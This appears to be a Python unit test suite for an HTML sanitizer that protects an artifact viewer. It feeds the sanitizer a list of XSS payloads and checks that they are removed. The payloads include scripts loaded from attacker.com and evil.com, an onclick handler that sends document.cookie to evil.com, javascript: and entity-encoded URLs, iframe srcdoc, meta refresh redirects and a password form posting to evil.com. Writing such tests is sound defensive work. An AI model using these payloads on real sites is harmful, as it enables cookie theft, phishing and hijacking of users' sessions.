"""
Phase 8 Security Test Suite: Secure Artifact Viewer & Multi-Layer Defense-in-Depth.

Verifies strict blocking/neutralization of:
1. Script injection (<script>, inline scripts, SVG scripts, malformed scripts)
2. Event-handler injection (onclick, onerror, onload, onmouseover, onfocus, onblur, etc.)
3. Javascript URLs (javascript:, vbscript:, entity-encoded, data:text/html)
4. Iframe abuse (nested frames, javascript src, iframe srcdoc)
5. Parent access & top-level frame manipulation (target="_top", target="_parent")
6. Unsafe resource loading (<object>, <embed>, <applet>, <base>, <meta http-equiv>, <form>)
7. Defense-in-depth Content Security Policy (CSP) enforcement and sandboxed wrapping.
"""

import unittest
from backend.security.sanitizer import (
    HTMLSanitizer,
    sanitize_html_artifact,
    build_secure_html_document,
    audit_html_security,
    ARTIFACT_CSP,
)


class TestArtifactSecurity(unittest.TestCase):
    """Unit and integration security tests for artifact sanitization and sandboxing."""

    # -------------------------------------------------------------
    # 1. Script Injection Tests
    # -------------------------------------------------------------
    def test_script_injection_blocked_and_removed(self):
        payloads = [
            "<script>alert('XSS-1')</script><p>Legitimate text</p>",
            "<SCRIPT src=\"https://attacker.com/malicious.js\"></SCRIPT><p>Legitimate text</p>",
            "<script type=\"text/javascript\">\ndocument.cookie='stolen';\n</script><p>Legitimate text</p>",
            "<svg><script>alert('svg-xss')</script><text>Safe SVG</text></svg>",
            "<script\nsrc='//evil.com/xss.js'>\n</script><div>Content</div>",
            "<ScRiPt>/* obfuscated */ alert(1);</sCrIpT><p>Safe</p>",
        ]

        for payload in payloads:
            sanitized = sanitize_html_artifact(payload)
            self.assertNotIn("<script", sanitized.lower(), f"Failed to strip script tag from: {payload}")
            self.assertNotIn("</script>", sanitized.lower(), f"Failed to strip closing script tag from: {payload}")
            self.assertNotIn("alert(", sanitized, f"Script payload survived in: {payload}")
            if "Legitimate text" in payload:
                self.assertIn("Legitimate text", sanitized, "Should preserve legitimate text where present")

    # -------------------------------------------------------------
    # 2. Event-Handler Injection Tests
    # -------------------------------------------------------------
    def test_event_handler_injection_blocked_and_removed(self):
        payloads = [
            '<img src="missing.jpg" onerror="alert(\'onerror-xss\')" alt="Test">',
            '<button onclick="fetch(\'https://evil.com/steal?c=\' + document.cookie)">Click</button>',
            '<div onmouseover="alert(\'hover-xss\')" class="card">Hover Card</div>',
            '<body onload="alert(\'onload-xss\')"><p>Body test</p></body>',
            '<input type="text" onfocus="alert(1)" onblur="alert(2)" value="Field">',
            '<div onmouseenter="malicious()" onmouseleave="malicious()">Interactive Box</div>',
            '<form onsubmit="return exfiltrate()">Submit form</form>',
            '<svg onload="alert(\'svg-onload\')"></svg>',
        ]

        for payload in payloads:
            sanitized = sanitize_html_artifact(payload)
            self.assertNotIn("onerror", sanitized.lower(), f"onerror handler found in: {sanitized}")
            self.assertNotIn("onclick", sanitized.lower(), f"onclick handler found in: {sanitized}")
            self.assertNotIn("onmouseover", sanitized.lower(), f"onmouseover handler found in: {sanitized}")
            self.assertNotIn("onload", sanitized.lower(), f"onload handler found in: {sanitized}")
            self.assertNotIn("onfocus", sanitized.lower(), f"onfocus handler found in: {sanitized}")
            self.assertNotIn("onsubmit", sanitized.lower(), f"onsubmit handler found in: {sanitized}")

    # -------------------------------------------------------------
    # 3. Javascript URLs Tests
    # -------------------------------------------------------------
    def test_javascript_urls_blocked_and_neutralized(self):
        payloads = [
            '<a href="javascript:alert(\'link-xss\')">Clickable Link</a>',
            '<a href="  javascript:void(window.location=\'http://evil.com\')  ">Spaced Link</a>',
            '<a href="jav&#x61;script:alert(1)">Entity Encoded Javascript</a>',
            '<a href="vbscript:msgbox(\'vbs-xss\')">VBScript Link</a>',
            '<img src="javascript:alert(\'img-src\')">',
            '<img src="data:text/html,<script>alert(\'data-html\')</script>">',
            '<form action="javascript:alert(\'form-action\')">',
        ]

        for payload in payloads:
            sanitized = sanitize_html_artifact(payload)
            self.assertNotIn("javascript:", sanitized.lower(), f"javascript: URL survived in: {sanitized}")
            self.assertNotIn("vbscript:", sanitized.lower(), f"vbscript: URL survived in: {sanitized}")
            self.assertNotIn("data:text/html", sanitized.lower(), f"data:text/html URI survived in: {sanitized}")

    # -------------------------------------------------------------
    # 4. Iframe Abuse Tests
    # -------------------------------------------------------------
    def test_iframe_abuse_neutralized(self):
        payloads = [
            '<iframe src="https://phishing.evil.com"></iframe>',
            '<iframe src="javascript:alert(\'iframe-js\')"></iframe>',
            '<iframe srcdoc="<script>alert(\'srcdoc-xss\')</script>"></iframe>',
            '<div>Parent frame <iframe src="http://nested.com">Nested</iframe></div>',
        ]

        for payload in payloads:
            sanitized = sanitize_html_artifact(payload)
            self.assertNotIn("<iframe", sanitized.lower(), f"Iframe tag was not neutralized in: {sanitized}")
            self.assertNotIn("javascript:", sanitized.lower(), f"Iframe JS survived in: {sanitized}")
            self.assertNotIn("srcdoc", sanitized.lower(), f"srcdoc survived in: {sanitized}")

    # -------------------------------------------------------------
    # 5. Parent Access and Frame Traversal Protection Tests
    # -------------------------------------------------------------
    def test_parent_access_and_top_navigation_neutralized(self):
        payloads = [
            '<a href="https://evil.com" target="_top">Break out of frame</a>',
            '<a href="https://evil.com" target="_parent">Hijack parent page</a>',
            '<a href="https://evil.com" target="_self">Self navigation</a>',
        ]

        for payload in payloads:
            sanitized = sanitize_html_artifact(payload)
            self.assertNotIn('target="_top"', sanitized, f"target='_top' found in: {sanitized}")
            self.assertNotIn('target="_parent"', sanitized, f"target='_parent' found in: {sanitized}")
            self.assertIn('rel="noopener noreferrer"', sanitized, f"Missing rel noopener in: {sanitized}")

    # -------------------------------------------------------------
    # 6. Unsafe Resource Loading Tests
    # -------------------------------------------------------------
    def test_unsafe_resource_loading_blocked(self):
        payloads = [
            '<object data="malicious.swf" type="application/x-shockwave-flash"></object>',
            '<embed src="payload.pdf" type="application/pdf"></embed>',
            '<applet code="Exploit.class" archive="exploit.jar"></applet>',
            '<base href="https://evil.com/hijack/">',
            '<meta http-equiv="refresh" content="0;url=https://evil.com">',
            '<link rel="import" href="https://evil.com/component.html">',
            '<form action="https://evil.com/collect" method="POST"><input name="pwd"></form>',
        ]

        for payload in payloads:
            sanitized = sanitize_html_artifact(payload)
            self.assertNotIn("<object", sanitized.lower(), f"<object> tag found in: {sanitized}")
            self.assertNotIn("<embed", sanitized.lower(), f"<embed> tag found in: {sanitized}")
            self.assertNotIn("<applet", sanitized.lower(), f"<applet> tag found in: {sanitized}")
            self.assertNotIn("<base", sanitized.lower(), f"<base> tag found in: {sanitized}")
            self.assertNotIn("http-equiv", sanitized.lower(), f"<meta http-equiv> found in: {sanitized}")
            self.assertNotIn("<form", sanitized.lower(), f"<form> tag found in: {sanitized}")

    # -------------------------------------------------------------
    # 7. Defense-in-Depth Document Wrapping and CSP Enforcement
    # -------------------------------------------------------------
    def test_defense_in_depth_document_wrapping_and_csp(self):
        dirty_input = """
        <div class="growth-card">
            <h2>Product-Led Growth Playbook</h2>
            <script>alert('steal')</script>
            <p>Focus on user habit loops and onboarding activation.</p>
            <a href="javascript:alert(1)" onclick="hack()">Explore loops</a>
        </div>
        """

        doc = build_secure_html_document(dirty_input, title="PLG Playbook")

        # 1. Check Document Structure
        self.assertIn("<!DOCTYPE html>", doc)
        self.assertIn("<html", doc)
        self.assertIn("<head>", doc)
        self.assertIn("<body>", doc)
        self.assertIn("<title>PLG Playbook</title>", doc)

        # 2. Check Content Security Policy Meta Tag
        self.assertIn('http-equiv="Content-Security-Policy"', doc)
        self.assertIn("default-src 'none'", doc)
        self.assertIn("sandbox;", doc)

        # 3. Check Referrer Policy
        self.assertIn('name="referrer" content="no-referrer"', doc)

        # 4. Check Content Sanitization
        self.assertNotIn("<script", doc.lower())
        self.assertNotIn("onclick", doc.lower())
        self.assertNotIn("javascript:", doc.lower())
        self.assertIn("Product-Led Growth Playbook", doc)
        self.assertIn("Focus on user habit loops", doc)

    # -------------------------------------------------------------
    # 8. Security Audit Helper Tests
    # -------------------------------------------------------------
    def test_security_audit_helper(self):
        clean_html = "<div class='card'><h3>Clean Growth Table</h3><p>Safe content</p></div>"
        clean_audit = audit_html_security(clean_html)
        self.assertTrue(clean_audit["is_safe"])
        self.assertEqual(len(clean_audit["detections"]), 0)

        malicious_html = "<div>Malicious <script>alert(1)</script><img src=x onerror=alert(2)></div>"
        dirty_audit = audit_html_security(malicious_html)
        self.assertFalse(dirty_audit["is_safe"])
        self.assertIn("dangerous_tag_with_content", dirty_audit["detections"])
        self.assertIn("event_handler_attribute", dirty_audit["detections"])


if __name__ == "__main__":
    unittest.main()
